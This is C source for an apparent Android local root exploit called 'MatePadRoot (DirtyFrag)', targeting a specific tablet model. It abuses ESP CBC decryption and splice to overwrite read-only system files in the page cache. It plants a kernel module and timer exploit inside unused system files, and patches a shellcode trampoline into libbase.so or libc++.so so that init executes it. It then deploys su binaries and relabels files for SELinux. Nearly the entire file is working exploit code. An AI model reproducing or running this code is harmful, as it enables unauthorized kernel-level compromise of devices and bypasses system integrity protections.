#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>
#include <unistd.h>
#include <fcntl.h>
#include <errno.h>
#include <sched.h>
#include <sys/syscall.h>
#include <sys/types.h>
#include <sys/socket.h>
#include <sys/uio.h>
#include <sys/wait.h>
#include <sys/stat.h>
#include <sys/utsname.h>
#include <sys/prctl.h>
#include <sys/xattr.h>
#include <netinet/in.h>
#include <arpa/inet.h>
#include "aes256.h"

#define eos(s) (s + strlen(s))

static int      g_encap_port;
static int      g_sender_port;
static uint32_t g_spi;
static uint8_t  g_aes_key[32];
static uint32_t g_seq = 1;

#define KSU_PRCTL_OPTION	0xDEADBEEFU
#define KSU_PRCTL_CMD_GRANT_ROOT 0U

static int  g_prefs_only = 0;
static int  g_auto_soft_reboot = -1;
static char g_ksu_prefs_path[256];
static int  g_ksu_uid = -1;
static char g_ksud_bin[256];
static char g_ksu_libksud_path[256];
static int  g_trigger_soft_reboot = 0;

struct PatchRestore {
    const char *lib;
    uint64_t    tramp_aligned;
    uint8_t     tramp_orig[16];
    uint64_t    shell_off;
    uint32_t    shell_padded;
    char        shell_orig[2048];
    int         valid;
};

static struct PatchRestore g_libcxx_r;

/* IV = AES256_ECB_DEC(key, old_content) XOR desired
 * When kernel CBC-decrypts: plaintext = AES_DEC(key, ciphertext) XOR IV
 *   = AES_DEC(key, old_content) XOR IV
 *   = AES_DEC(key, old_content) XOR (AES_DEC(key, old_content) XOR desired)
 *   = desired
 */
static void compute_iv(const uint8_t old_content[16], const uint8_t desired[16], uint8_t iv[16]) {
    uint8_t dec[16];
    aes256_ecb_decrypt(g_aes_key, old_content, dec);
    for (int i = 0; i < 16; i++)
        iv[i] = dec[i] ^ desired[i];
}

/* Send one CBC write.
 * ESP layout: SPI(4) + Seq(4) + IV(16) + ciphertext==file_page(16) = 40 bytes.
 * The target page is spliced from the app's read-only file descriptor.
 */
static int do_one_write_cbc(int pipe_rd, int pipe_wr, int sk_send, int file_fd,
                            off_t offset, const uint8_t iv[16]) {
    uint8_t hdr[24];
    *(uint32_t *)(hdr + 0) = htonl(g_spi);
    *(uint32_t *)(hdr + 4) = htonl(g_seq++);
    memcpy(hdr + 8, iv, 16);

    struct iovec iov = {.iov_base = hdr, .iov_len = 24};
    if (vmsplice(pipe_wr, &iov, 1, SPLICE_F_GIFT) != 24) {
        printf("vmsplice hdr failed: %s\n", strerror(errno)); return -1;
    }

    off_t off = offset;
    if (splice(file_fd, &off, pipe_wr, NULL, 16, SPLICE_F_MOVE) != 16) {
        printf("splice file failed: %s\n", strerror(errno)); return -1;
    }

    ssize_t s = splice(pipe_rd, NULL, sk_send, NULL, 40, 0);
    if (s != 40) { printf("splice pipe->udp: %zd expected 40\n", s); return -1; }
    return 0;
}

/* Patch len bytes of payload into a readable system file at offset foff.
 * Writes in 16-byte CBC blocks. len must be a multiple of 16.
 */
static int patch_file_cbc(const char *path, const char *payload, size_t len,
                           size_t foff) {
    if (len % 16 != 0) {
        printf("patch_file_cbc: len=%zu not multiple of 16\n", len);
        return -1;
    }

    int sk_send = socket(AF_INET, SOCK_DGRAM, 0);
    if (sk_send < 0) { printf("socket failed: %s\n", strerror(errno)); return -1; }
    int opt = 1;
    setsockopt(sk_send, SOL_SOCKET, SO_REUSEADDR, &opt, sizeof(opt));
    struct sockaddr_in src = {
        .sin_family = AF_INET,
        .sin_port   = htons((uint16_t)g_sender_port),
        .sin_addr   = {.s_addr = htonl(INADDR_LOOPBACK)},
    };
    if (bind(sk_send, (struct sockaddr *)&src, sizeof(src)) < 0)
        printf("bind port %d failed: %s\n", g_sender_port, strerror(errno));
    struct sockaddr_in dst = {
        .sin_family = AF_INET,
        .sin_port   = htons((uint16_t)g_encap_port),
        .sin_addr   = {.s_addr = htonl(INADDR_LOOPBACK)},
    };
    if (connect(sk_send, (struct sockaddr *)&dst, sizeof(dst)) < 0) {
        printf("connect failed: %s\n", strerror(errno));
        close(sk_send); return -1;
    }

    int file_fd = open(path, O_RDONLY);
    if (file_fd < 0) {
        printf("open %s failed: %s\n", path, strerror(errno));
        close(sk_send); return -1;
    }

    int pfd[2];
    if (pipe(pfd) < 0) {
        printf("pipe failed: %s\n", strerror(errno));
        close(file_fd); close(sk_send); return -1;
    }

    int rc = 0;
    for (size_t i = 0; i < len / 16; i++) {
        off_t off = (off_t)(foff + i * 16);
        uint8_t old_content[16] = {0};

        if (pread(file_fd, old_content, 16, off) != 16) {
            printf("pread at 0x%lx failed: %s\n", (long)off, strerror(errno));
            rc = -1; break;
        }

        uint8_t desired[16] = {0};
        memcpy(desired, payload + i * 16, 16);

        uint8_t iv[16];
        compute_iv(old_content, desired, iv);

        if (do_one_write_cbc(pfd[0], pfd[1], sk_send, file_fd, off, iv) < 0) {
            printf("write #%zu at 0x%lx failed\n", i, (long)off);
            rc = -1; break;
        }
    }

    close(pfd[0]); close(pfd[1]);
    close(file_fd);
    close(sk_send);
    if (rc == 0) printf("patched %zu bytes to %s+0x%zx\n", len, path, foff);
    return rc;
}

/* ---- embedded payloads ---- */

extern char libcxx_start[];
extern char libcxx_data[];
extern uint32_t libcxx_len;
extern char libcxx_first_inst_copy[];

asm(
    ".section .rodata\n"
    ".global ksu_bky_ko_start\n.global ksu_bky_ko_end\n"
    "ksu_bky_ko_start:\n.incbin \"ksu_bky.ko\"\nksu_bky_ko_end:\n"
);
extern char ksu_bky_ko_start[], ksu_bky_ko_end[];

asm(
    ".section .rodata\n"
    ".global timer_dyn_start\n.global timer_dyn_end\n"
    "timer_dyn_start:\n.incbin \"timer_dyn\"\ntimer_dyn_end:\n"
);
extern char timer_dyn_start[], timer_dyn_end[];

asm(
    ".section .rodata\n"
    ".global bky_profile_start\n.global bky_profile_end\n"
    "bky_profile_start:\n.incbin \"bky_profile.bin\"\nbky_profile_end:\n"
);
extern char bky_profile_start[], bky_profile_end[];

asm(
    ".section .rodata\n"
    ".global ksu_su_bin_start\n.global ksu_su_bin_end\n"
    "ksu_su_bin_start:\n.incbin \"ksu_su_bin\"\nksu_su_bin_end:\n"
);
extern char ksu_su_bin_start[], ksu_su_bin_end[];

asm(
    ".section .rodata\n"
    ".global ksu_ksud_wrapper_bin_start\n.global ksu_ksud_wrapper_bin_end\n"
    "ksu_ksud_wrapper_bin_start:\n.incbin \"ksu_ksud_wrapper_bin\"\nksu_ksud_wrapper_bin_end:\n"
);
extern char ksu_ksud_wrapper_bin_start[], ksu_ksud_wrapper_bin_end[];

/* Pad payload to a multiple of 16 bytes in a heap buffer. Caller must free(). */
static char *pad16(const char *data, size_t len, size_t *out_len) {
    size_t padded = (len + 15) & ~(size_t)15;
    char *buf = calloc(1, padded);
    if (buf) memcpy(buf, data, len);
    *out_len = padded;
    return buf;
}

/* ---- root bridge + KernelSU preference application ---- */

static int write_all_fd(int fd, const char *buf, size_t len) {
    while (len > 0) {
        ssize_t n = write(fd, buf, len);
        if (n < 0) {
            if (errno == EINTR) continue;
            return -1;
        }
        buf += n;
        len -= (size_t)n;
    }
    return 0;
}

/*
 * Ask the KernelSU LKM to bind this app UID and grant root to this process.
 * The module recognizes the libmatepadroot.so cmdline, binds the app UID, and
 * therefore also authorizes later `su` calls from this app.  The loop covers
 * the small window between exploit() returning and the init hook's
 * finit_module() finishing.
 */
static int acquire_root_bridge(void) {
    for (int i = 0; i < 40; i++) {
        uint32_t reply = 0;
        (void)prctl((int)KSU_PRCTL_OPTION, (unsigned long)KSU_PRCTL_CMD_GRANT_ROOT,
                    0UL, 0UL, (unsigned long)&reply);
        if (reply == KSU_PRCTL_OPTION) {
            printf("root bridge ready (uid=%d)\n", getuid());
            return 0;
        }
        usleep(250000);
    }
    printf("root bridge unavailable (module not ready or app not authorized)\n");
    return -1;
}

static int enter_init_mount_ns(void) {
    int fd = open("/proc/1/ns/mnt", O_RDONLY | O_CLOEXEC);
    if (fd < 0) {
        printf("init mount namespace open failed: %s\n", strerror(errno));
        return -1;
    }
    int rc = setns(fd, CLONE_NEWNS);
    int saved = errno;
    close(fd);
    if (rc == 0) {
        printf("entered init mount namespace\n");
        return 0;
    }
    printf("init mount namespace setns failed: %s\n", strerror(saved));
    errno = saved;
    return -1;
}

static int write_file_from_memory(const char *path, const char *data, size_t len) {
    int fd = open(path, O_WRONLY | O_CREAT | O_TRUNC, 0755);
    if (fd < 0) {
        printf("deploy: open %s failed: %s\n", path, strerror(errno));
        return -1;
    }
    int rc = write_all_fd(fd, data, len);
    if (rc != 0)
        printf("deploy: write %s failed: %s\n", path, strerror(errno));
    close(fd);
    return rc;
}

static int copy_file_path(const char *src, const char *dst) {
    int in = open(src, O_RDONLY);
    if (in < 0) {
        printf("deploy: open %s failed: %s\n", src, strerror(errno));
        return -1;
    }
    int out = open(dst, O_WRONLY | O_CREAT | O_TRUNC, 0755);
    if (out < 0) {
        printf("deploy: open %s failed: %s\n", dst, strerror(errno));
        close(in);
        return -1;
    }
    char buf[65536];
    int rc = 0;
    for (;;) {
        ssize_t n = read(in, buf, sizeof(buf));
        if (n < 0) {
            if (errno == EINTR) continue;
            printf("deploy: read %s failed: %s\n", src, strerror(errno));
            rc = -1;
            break;
        }
        if (n == 0) break;
        if (write_all_fd(out, buf, (size_t)n) != 0) {
            printf("deploy: write %s failed: %s\n", dst, strerror(errno));
            rc = -1;
            break;
        }
    }
    close(in);
    close(out);
    return rc;
}

static int set_selinux_label(const char *path, const char *label, int symlink) {
    if (symlink)
        return lsetxattr(path, "security.selinux", label, strlen(label), 0);
    return setxattr(path, "security.selinux", label, strlen(label), 0);
}

/*
 * One-time (idempotent) KernelSU userspace deployment without ADB.  The app
 * embeds su and the ksud driver-fd wrapper; libksud.so is copied from the
 * installed KernelSU Manager APK's nativeLibraryDir before the Manager runs.
 * /data/adb and /data/adb/su must be system_file on BKY-W09 so the
 * untrusted_app Manager fallback `su` can traverse and execute /data/adb/su.
 */
static int deploy_ksu_userspace(void) {
    static const char *const dirs[] = {
        "/data/adb",
        "/data/adb/ksu",
        "/data/adb/ksu/bin",
        "/data/adb/ksu/lib",
        "/data/adb/ksu/log",
        "/data/adb/ksu/module_configs",
        "/data/adb/ksu/profile",
        "/data/adb/ksu/profile/selinux",
        "/data/adb/ksu/profile/templates",
        "/data/adb/modules",
    };

    if (!g_ksu_libksud_path[0] || access(g_ksu_libksud_path, R_OK) != 0) {
        printf("KernelSU userspace deploy skipped: libksud.so unavailable\n");
        return -1;
    }

    for (size_t i = 0; i < sizeof(dirs) / sizeof(dirs[0]); i++) {
        if (mkdir(dirs[i], 0700) < 0 && errno != EEXIST) {
            printf("deploy: mkdir %s failed: %s\n", dirs[i], strerror(errno));
            return -1;
        }
        (void)chown(dirs[i], 0, 0);
        if (strcmp(dirs[i], "/data/adb") == 0)
            (void)chmod(dirs[i], 0711);
        else if (strcmp(dirs[i], "/data/adb/ksu") == 0 ||
                 strcmp(dirs[i], "/data/adb/modules") == 0)
            (void)chmod(dirs[i], 0700);
        else
            (void)chmod(dirs[i], 0755);
    }

    if (write_file_from_memory("/data/adb/ksu/bin/ksud", ksu_ksud_wrapper_bin_start,
                               (size_t)(ksu_ksud_wrapper_bin_end - ksu_ksud_wrapper_bin_start)) != 0 ||
        write_file_from_memory("/data/adb/ksu/bin/su", ksu_su_bin_start,
                               (size_t)(ksu_su_bin_end - ksu_su_bin_start)) != 0 ||
        write_file_from_memory("/data/adb/su", ksu_su_bin_start,
                               (size_t)(ksu_su_bin_end - ksu_su_bin_start)) != 0 ||
        copy_file_path(g_ksu_libksud_path, "/data/adb/ksu/bin/ksud.real") != 0) {
        return -1;
    }

    const char *files[] = {
        "/data/adb/ksu/bin/ksud",
        "/data/adb/ksu/bin/su",
        "/data/adb/ksu/bin/ksud.real",
        "/data/adb/su",
    };
    for (size_t i = 0; i < sizeof(files) / sizeof(files[0]); i++) {
        (void)chown(files[i], 0, 0);
        (void)chmod(files[i], 0755);
    }

    (void)unlink("/data/adb/ksud");
    if (symlink("/data/adb/ksu/bin/ksud", "/data/adb/ksud") != 0)
        printf("deploy: symlink ksud failed: %s\n", strerror(errno));

    if (set_selinux_label("/data/adb", "u:object_r:system_file:s0", 0) != 0)
        printf("deploy: label /data/adb failed: %s\n", strerror(errno));
    if (set_selinux_label("/data/adb/su", "u:object_r:system_file:s0", 0) != 0)
        printf("deploy: label /data/adb/su failed: %s\n", strerror(errno));
    (void)set_selinux_label("/data/adb/ksud", "u:object_r:system_file:s0", 1);

    printf("KernelSU userspace deployed (/data/adb)\n");
    return 0;
}

static int read_selinux_ctx(const char *path, char *ctx, size_t ctx_sz) {
    ssize_t n = getxattr(path, "security.selinux", ctx, ctx_sz - 1);
    if (n <= 0) return -1;
    if ((size_t)n >= ctx_sz) n = (ssize_t)(ctx_sz - 1);
    ctx[n] = '\0';
    /* xattr value is NUL-terminated; trim any trailing NUL for setxattr. */
    while (n > 0 && ctx[n - 1] == '\0') {
        ctx[--n] = '\0';
    }
    return n > 0 ? 0 : -1;
}

static void stop_ksu_manager(void) {
    pid_t pid = fork();
    if (pid == 0) {
        int dn = open("/dev/null", O_WRONLY);
        if (dn >= 0) {
            (void)dup2(dn, STDOUT_FILENO);
            (void)dup2(dn, STDERR_FILENO);
            if (dn > STDERR_FILENO) close(dn);
        }
        execl("/system/bin/am", "am", "force-stop", "me.weishu.kernelsu",
              (char *)NULL);
        _exit(127);
    }
    if (pid > 0) {
        int st = 0;
        TEMP_FAILURE_RETRY(waitpid(pid, &st, 0));
    }
}

static int apply_ksu_soft_reboot_pref(void) {
    if (g_auto_soft_reboot < 0) {
        printf("KernelSU soft_reboot preference: unchanged\n");
        return 0;
    }
    if (!g_ksu_prefs_path[0] || g_ksu_uid <= 0) {
        printf("KernelSU soft_reboot preference: skipped (KernelSU Manager data unavailable)\n");
        return 0;
    }

    /* Make sure a running Manager reloads the modified SharedPreferences XML. */
    stop_ksu_manager();

    const char *val = g_auto_soft_reboot ? "true" : "false";
    char out[32768];
    size_t out_len = 0;
    int existed = 0;

    int rfd = open(g_ksu_prefs_path, O_RDONLY);
    if (rfd >= 0) {
        char in[16384];
        ssize_t n = read(rfd, in, sizeof(in) - 1);
        close(rfd);
        if (n > 0) {
            in[n] = '\0';
            existed = 1;
            char *p = strstr(in, "name=\"soft_reboot\"");
            int replaced = 0;
            if (p) {
                char *v = strstr(p, "value=\"");
                if (v && v < in + n) {
                    v += 7; /* value=" */
                    char *q = memchr(v, '"', (size_t)(in + n - v));
                    if (q) {
                        size_t prefix = (size_t)(v - in);
                        size_t suffix = (size_t)(in + n - q);
                        if (prefix + strlen(val) + suffix < sizeof(out)) {
                            memcpy(out, in, prefix);
                            memcpy(out + prefix, val, strlen(val));
                            memcpy(out + prefix + strlen(val), q, suffix);
                            out_len = prefix + strlen(val) + suffix;
                            out[out_len] = '\0';
                            replaced = 1;
                        }
                    }
                }
            }
            if (!replaced) {
                char *m = strstr(in, "</map>");
                if (m) {
                    char line[128];
                    int ll = snprintf(line, sizeof(line),
                                      "    <boolean name=\"soft_reboot\" value=\"%s\" />\n",
                                      val);
                    size_t before = (size_t)(m - in);
                    size_t after = (size_t)(in + n - m);
                    if (ll > 0 && before + (size_t)ll + after < sizeof(out)) {
                        memcpy(out, in, before);
                        memcpy(out + before, line, (size_t)ll);
                        memcpy(out + before + ll, m, after);
                        out_len = before + (size_t)ll + after;
                        out[out_len] = '\0';
                        replaced = 1;
                    }
                }
            }
            if (!replaced) existed = 0; /* rewrite as fresh XML */
        }
    }

    if (!existed) {
        snprintf(out, sizeof(out),
                 "<?xml version='1.0' encoding='utf-8' standalone='yes' ?>\n"
                 "<map>\n"
                 "    <boolean name=\"soft_reboot\" value=\"%s\" />\n"
                 "</map>\n", val);
        out_len = strlen(out);
    }

    /* Ensure the shared_prefs directory exists for the first Manager launch. */
    char dir[256], data_dir[256];
    snprintf(dir, sizeof(dir), "%s", g_ksu_prefs_path);
    char *slash = strrchr(dir, '/');
    if (slash) *slash = '\0';
    snprintf(data_dir, sizeof(data_dir), "%s", dir);
    slash = strrchr(data_dir, '/');
    if (slash) *slash = '\0';

    int made_dir = 0;
    if (mkdir(dir, 0770) == 0) made_dir = 1;

    int wfd = open(g_ksu_prefs_path, O_WRONLY | O_CREAT | O_TRUNC, 0660);
    if (wfd < 0) {
        printf("KernelSU soft_reboot preference: open %s failed: %s\n",
               g_ksu_prefs_path, strerror(errno));
        return -1;
    }
    if (write_all_fd(wfd, out, out_len) != 0) {
        printf("KernelSU soft_reboot preference: write failed: %s\n", strerror(errno));
        close(wfd);
        return -1;
    }
    close(wfd);

    if (!existed || made_dir) {
        char ctx[256];
        int have_ctx = read_selinux_ctx(data_dir, ctx, sizeof(ctx)) == 0;
        if (made_dir) {
            (void)chown(dir, (uid_t)g_ksu_uid, (gid_t)g_ksu_uid);
            (void)chmod(dir, 0770);
            if (have_ctx)
                (void)setxattr(dir, "security.selinux", ctx, strlen(ctx), 0);
        }
        if (!existed) {
            (void)chown(g_ksu_prefs_path, (uid_t)g_ksu_uid, (gid_t)g_ksu_uid);
            (void)chmod(g_ksu_prefs_path, 0660);
            if (have_ctx)
                (void)setxattr(g_ksu_prefs_path, "security.selinux", ctx,
                               strlen(ctx), 0);
        }
    }

    /* Drop a stale SharedPreferences .bak so Android cannot restore old XML. */
    char bak[300];
    snprintf(bak, sizeof(bak), "%s.bak", g_ksu_prefs_path);
    (void)unlink(bak);

    printf("KernelSU soft_reboot preference -> %s\n", val);
    return 0;
}

/*
 * Trigger KernelSU's userspace soft reboot after a successful root.  The ksud
 * wrapper supplies the anon_inode driver fd and ksud.real daemonizes itself; the
 * fixed LKM makes its daemon fall back to setpgid(0, 0), so it survives the
 * stop/start cycle.
 */
static int trigger_ksu_soft_reboot(void) {
    if (!g_ksud_bin[0]) {
        printf("KernelSU soft reboot skipped: ksud path unavailable\n");
        return -1;
    }
    printf("KernelSU soft reboot: starting...\n");
    pid_t pid = fork();
    if (pid < 0) {
        printf("KernelSU soft reboot fork failed: %s\n", strerror(errno));
        return -1;
    }
    if (pid == 0) {
        int dn = open("/dev/null", O_WRONLY);
        if (dn >= 0) {
            (void)dup2(dn, STDOUT_FILENO);
            (void)dup2(dn, STDERR_FILENO);
            if (dn > STDERR_FILENO) close(dn);
        }
        execl(g_ksud_bin, g_ksud_bin, "soft-reboot", (char *)NULL);
        _exit(127);
    }
    int status = 0;
    while (waitpid(pid, &status, 0) < 0 && errno == EINTR) {}
    if (!WIFEXITED(status) || WEXITSTATUS(status) != 0) {
        printf("KernelSU soft reboot command failed (status=0x%x)\n", status);
        return -1;
    }
    printf("KernelSU soft reboot triggered\n");
    return 0;
}

/*
 * Detach a root helper that survives the userspace stop/start cycle and opens
 * KernelSU Manager once sys.boot_completed returns to 1.
 */
static void spawn_manager_opener(void) {
    pid_t pid = fork();
    if (pid < 0)
        return;
    if (pid == 0) {
        (void)setsid();
        pid_t pid2 = fork();
        if (pid2 > 0)
            _exit(0);
        if (pid2 < 0)
            _exit(1);
        int dn = open("/dev/null", O_RDWR);
        if (dn >= 0) {
            (void)dup2(dn, STDIN_FILENO);
            (void)dup2(dn, STDOUT_FILENO);
            (void)dup2(dn, STDERR_FILENO);
            if (dn > STDERR_FILENO) close(dn);
        }
        execl("/system/bin/sh", "sh", "-c",
              "i=0; while [ \"$(getprop sys.boot_completed)\" = 1 ] && "
              "[ $i -lt 15 ]; do sleep 1; i=$((i+1)); done; i=0; "
              "while [ \"$(getprop sys.boot_completed)\" != 1 ] && "
              "[ $i -lt 90 ]; do sleep 1; i=$((i+1)); done; "
              "am start -n me.weishu.kernelsu/.ui.MainActivity",
              (char *)NULL);
        _exit(127);
    }
    int st = 0;
    while (waitpid(pid, &st, 0) < 0 && errno == EINTR) {}
}

int find_hook_target(const char *lib, const char *sym,
                     uint64_t *hook, uint64_t *payload, uint32_t *first_insn,
                     size_t shellcode_size);

static int patch_hook(const char *lib, const char *sym,
                      char *stage_data, uint32_t stage_len, char *stage_start,
                      char *first_inst_copy, struct PatchRestore *restore) {
    const uint32_t BRANCH = 0x14000000;
    uint32_t start_delta = (uint32_t)(stage_start - stage_data);

    size_t padded; char *buf = pad16(stage_data, stage_len, &padded);
    if (!buf) { printf("patch: %s - pad16 alloc failed\n", lib); return -1; }

    if (padded > sizeof(restore->shell_orig)) {
        printf("shellcode too large to save (%zu)\n", padded);
        free(buf); return -1;
    }

    uint64_t hook_off, shell_off; uint32_t first_insn;
    printf("Finding symbol offsets for %s:\n", lib);
    if (find_hook_target(lib, sym, &hook_off, &shell_off, &first_insn, padded)) {
        printf("failed to find offsets for %s\n", lib); free(buf); return 1;
    }
    printf("Found: hook=0x%lx shellcode=0x%lx len=%u\n", hook_off, shell_off, stage_len);

    uint32_t hook_insn = BRANCH | (((shell_off + start_delta - hook_off) >> 2) & 0x3ffffff);

    if (first_insn == hook_insn) {
        printf("%s already patched\n", lib); free(buf); return 0;
    }
    uint32_t jmpback = BRANCH |
        (((hook_off + 4) - (shell_off + stage_len - 4)) >> 2 & 0x3ffffff);
    *(uint32_t *)&buf[stage_len - 4] = jmpback;
    *(uint32_t *)&buf[first_inst_copy - stage_data] = first_insn;

    uint64_t aligned = hook_off & ~(uint64_t)15;
    int fd = open(lib, O_RDONLY);
    if (fd < 0) { printf("open %s failed: %s\n", lib, strerror(errno)); free(buf); return -1; }
    int ok = pread(fd, restore->shell_orig, padded,  (off_t)shell_off) == (ssize_t)padded
          && pread(fd, restore->tramp_orig, 16,       (off_t)aligned)  == 16;
    close(fd);
    if (!ok) { printf("pread %s save failed\n", lib); free(buf); return -1; }

    restore->lib           = lib;
    restore->shell_off     = shell_off;
    restore->shell_padded  = (uint32_t)padded;
    restore->tramp_aligned = aligned;
    restore->valid         = 1;

    printf("patch: %s <- shellcode (%zu bytes)\n", lib, padded);
    int ret = patch_file_cbc(lib, buf, padded, shell_off);
    free(buf);
    if (ret) { printf("patch: %s shellcode patch failed: %d\n", lib, ret); return ret; }

    int pos = (int)(hook_off & 15);
    uint8_t blk[16];
    memcpy(blk, restore->tramp_orig, 16);
    memcpy(&blk[pos], &hook_insn, 4);
    printf("patch: %s <- trampoline (16 bytes)\n", lib);
    int ret2 = patch_file_cbc(lib, (char *)blk, 16, (size_t)aligned);
    if (ret2) printf("patch: %s trampoline patch failed: %d\n", lib, ret2);
    return ret2;
}

static int createOrphanProcess(void) {
    printf("Triggering hook...\n");
    int pid = fork();
    if (pid < 0) { printf("Failed to create orphan: %s\n", strerror(errno)); return -1; }
    if (pid == 0) {
        int pid2 = fork();
        if (pid2 == 0) { sleep(1); _exit(0); }
        _exit(0);
    }
    TEMP_FAILURE_RETRY(waitpid(pid, NULL, 0));
    return 0;
}

static int hex_to_bytes(const char *hex, uint8_t *out, size_t len) {
    if (strlen(hex) != len * 2) return -1;
    for (size_t i = 0; i < len; i++) {
        unsigned int b;
        if (sscanf(hex + i * 2, "%2x", &b) != 1) return -1;
        out[i] = (uint8_t)b;
    }
    return 0;
}

static void usage(const char *argv0) {
    fprintf(stderr,
            "usage: %s --encap-port N --sender-port N --spi N --aes-key HEX\n"
            "       [--auto-soft-reboot 0|1 --ksu-prefs PATH --ksu-uid UID\n"
            "        --ksud-bin PATH --trigger-soft-reboot 0|1]\n"
            "       %s --prefs-only [same preference options]\n",
            argv0, argv0);
}

static int setup(int argc, char **argv) {
    int encap_port = 0, sender_port = 0;
    uint32_t spi = 0;
    uint8_t aes_key[32];
    int have_aes = 0;

    for (int i = 1; i < argc; i++) {
        const char *a = argv[i];
        if (!strcmp(a, "--encap-port") && i + 1 < argc)
            encap_port = atoi(argv[++i]);
        else if (!strcmp(a, "--sender-port") && i + 1 < argc)
            sender_port = atoi(argv[++i]);
        else if (!strcmp(a, "--spi") && i + 1 < argc)
            spi = (uint32_t)strtoul(argv[++i], NULL, 0);
        else if (!strcmp(a, "--aes-key") && i + 1 < argc)
            have_aes = hex_to_bytes(argv[++i], aes_key, sizeof(aes_key)) == 0;
        else if (!strcmp(a, "--prefs-only"))
            g_prefs_only = 1;
        else if (!strcmp(a, "--auto-soft-reboot") && i + 1 < argc) {
            const char *v = argv[++i];
            g_auto_soft_reboot = (v[0] == '1' || v[0] == 't' || v[0] == 'T') ? 1 : 0;
        } else if (!strcmp(a, "--ksu-prefs") && i + 1 < argc)
            snprintf(g_ksu_prefs_path, sizeof(g_ksu_prefs_path), "%s", argv[++i]);
        else if (!strcmp(a, "--ksu-uid") && i + 1 < argc)
            g_ksu_uid = atoi(argv[++i]);
        else if (!strcmp(a, "--ksud-bin") && i + 1 < argc)
            snprintf(g_ksud_bin, sizeof(g_ksud_bin), "%s", argv[++i]);
        else if (!strcmp(a, "--ksu-libksud") && i + 1 < argc)
            snprintf(g_ksu_libksud_path, sizeof(g_ksu_libksud_path), "%s", argv[++i]);
        else if (!strcmp(a, "--trigger-soft-reboot") && i + 1 < argc) {
            const char *v = argv[++i];
            g_trigger_soft_reboot = (v[0] == '1' || v[0] == 't' || v[0] == 'T') ? 1 : 0;
        }
        else { usage(argv[0]); return 2; }
    }
    if (g_prefs_only) {
        printf("=== MatePadRoot (prefs-only) ===\n");
        return 0;
    }
    if (!encap_port || !sender_port || !spi || !have_aes) {
        usage(argv[0]); return 2;
    }

    g_encap_port  = encap_port;
    g_sender_port = sender_port;
    g_spi         = spi;
    g_seq         = 1;
    memcpy(g_aes_key, aes_key, 32);

    printf("=== MatePadRoot (DirtyFrag) setup ===\n");
    printf("encap port: %d\n", encap_port);
    printf("spi: 0x%x\n", spi);
    return 0;
}

static int patch_runtime_payloads(void) {
    printf("\n=== kernel module / timer payloads ===\n");
    size_t plen;
    char *buf;

    /* 1. Route A BKY-W09 KernelSU-compatible LKM -> unused system_file container.
     *    /system/etc/NOTICE.txt is a large system_file-labelled file not used at
     *    runtime; init is allowed to load system_file modules via finit_module. */
    buf = pad16(ksu_bky_ko_start, (size_t)(ksu_bky_ko_end - ksu_bky_ko_start), &plen);
    if (!buf) return 3;
    printf("ksu_bky.ko: patching %zu bytes to /system/etc/NOTICE.txt\n", plen);
    int ret = patch_file_cbc("/system/etc/NOTICE.txt", buf, plen, 0);
    free(buf);
    printf("ksu_bky.ko patch rc=%d\n", ret);
    if (ret) return 4;

    /* 2. Dynamic timer exploit -> unused system_file container (/system/bin/ld.mc). */
    buf = pad16(timer_dyn_start, (size_t)(timer_dyn_end - timer_dyn_start), &plen);
    if (!buf) return 3;
    printf("timer_dyn: patching %zu bytes to /system/bin/ld.mc\n", plen);
    ret = patch_file_cbc("/system/bin/ld.mc", buf, plen, 0);
    free(buf);
    printf("timer_dyn patch rc=%d\n", ret);
    if (ret) return 5;

    /* 3. Timer profile JSON -> unused system_file container. */
    buf = pad16(bky_profile_start, (size_t)(bky_profile_end - bky_profile_start), &plen);
    if (!buf) return 3;
    printf("bky_profile: patching %zu bytes to /system/etc/native_packages_z.xml\n", plen);
    ret = patch_file_cbc("/system/etc/native_packages_z.xml", buf, plen, 0);
    free(buf);
    printf("bky_profile patch rc=%d\n", ret);
    if (ret) return 6;

    return 0;
}

static int exploit(void) {
    printf("\n=== exploit (patching files) ===\n");
    if (patch_runtime_payloads() != 0) {
        printf("ERROR: runtime payload patch failed\n");
        return 3;
    }
    printf("\n=== installing hook ===\n");
    /* Bridge into init: hook libbase LogMessage destructor; when init reaps
     * our orphan it logs on its main thread and executes the payload. */
    int hook_rc = patch_hook("/system/lib64/libbase.so",
                             "_ZN7android4base10LogMessageD1Ev",
                             libcxx_data, libcxx_len, libcxx_start, libcxx_first_inst_copy,
                             &g_libcxx_r);
    printf("hook(libbase) rc=%d\n", hook_rc);
    if (hook_rc) {
        hook_rc = patch_hook("/system/lib64/libc++.so",
                             "_ZNSt3__113basic_ostreamIcNS_11char_traitsIcEEE6sentryC1ERS3_",
                             libcxx_data, libcxx_len, libcxx_start, libcxx_first_inst_copy,
                             &g_libcxx_r);
        printf("hook(libc++) rc=%d\n", hook_rc);
    }
    if (hook_rc) {
        printf("patch: ERROR - failed to install hook\n");
        return 3;
    }

    printf("\n=== init ===\n");
    for (int i = 0; i < 12; i++) { createOrphanProcess(); usleep(150000); }
    sleep(5);
    printf("done - KernelSU kernel module load triggered\n");
    return 0;
}

int main(int argc, char **argv) {
    setvbuf(stdout, NULL, _IONBF, 0);
    if (setup(argc, argv) != 0) return 2;

    if (g_prefs_only) {
        if (acquire_root_bridge() != 0)
            return 3;
        (void)enter_init_mount_ns();
        (void)deploy_ksu_userspace();
        int arc = apply_ksu_soft_reboot_pref();
        if (g_trigger_soft_reboot && g_auto_soft_reboot == 1) {
            if (trigger_ksu_soft_reboot() == 0) {
                spawn_manager_opener();
                return 10;
            }
        }
        return arc == 0 ? 0 : 4;
    }

    int rc = exploit();
    if (rc != 0)
        return rc;
    if (acquire_root_bridge() != 0)
        return 0;
    (void)enter_init_mount_ns();
    (void)deploy_ksu_userspace();
    (void)apply_ksu_soft_reboot_pref();
    if (g_trigger_soft_reboot && g_auto_soft_reboot == 1) {
        if (trigger_ksu_soft_reboot() == 0) {
            spawn_manager_opener();
            return 10;
        }
    }
    return 0;
}
